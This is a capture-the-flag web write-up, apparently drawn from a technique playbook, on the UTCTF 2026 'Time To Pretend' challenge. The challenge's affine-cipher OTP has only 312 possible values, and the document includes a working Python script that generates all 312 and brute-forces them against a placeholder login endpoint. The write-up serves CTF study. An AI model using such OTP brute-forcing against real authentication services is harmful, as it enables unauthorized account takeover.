# CTF Web - Auth & Access Control Attacks - Affine Cipher OTP Brute-Force (UTCTF 2026)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8E2696BED56F4442`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-and-access.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#affine-cipher-otp-brute-force-utctf-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(Time To Pretend): OTP is generated using an affine cipher (char * mult + add) % 26 on the username. The affine cipher's mathematical constraints limit the keyspace to only 312 possible OTPs regardless of username length.

## Concept

Apply the documented Affine Cipher OTP Brute-Force (UTCTF 2026) technique when a challenge shows the same pattern.

## Objective

Apply the documented Affine Cipher OTP Brute-Force (UTCTF 2026) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- (Time To Pretend): OTP is generated using an affine cipher (char * mult + add) % 26 on the username. The affine cipher's mathematical constraints limit the keyspace to only 312 pos
- Affine Cipher OTP Brute-Force (UTCTF 2026)

## Tools

python

## Phases

### analysis: Recognize Affine Cipher OTP Brute-Force (UTCTF 2026)

(Time To Pretend): OTP is generated using an affine cipher (char * mult + add) % 26 on the username. The affine cipher's mathematical constraints limit the keyspace to only 312 possible OTPs regardless of username length.

### exploitation: Affine Cipher OTP Brute-Force (UTCTF 2026)

Apply the documented affine cipher otp brute-force (utctf 2026) technique with challenge-specific parameters and inspect the result.

```python
from math import gcd

USERNAME = "timothy"
VALID_MULTS = [m for m in range(1, 26) if gcd(m, 26) == 1]

def gen_otp(username, mult, add):
    return "".join(
        chr(ord("a") + ((ord(c) - ord("a")) * mult + add) % 26)
        for c in username
    )

# Generate all 312 possible OTPs
otps = set()
for mult in VALID_MULTS:
    for add in range(26):
        otps.add(gen_otp(USERNAME, mult, add))

# Brute-force via requests
import requests
for otp in otps:
    r = requests.post("http://target/auth",
                      json={"username": USERNAME, "otp": otp})
    if "success" in r.text.lower() or r.status_code == 200:
        print(f"[+] Valid OTP: {otp}")
        print(r.text)
        break
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-and-access.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access.md#affine-cipher-otp-brute-force-utctf-2026

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
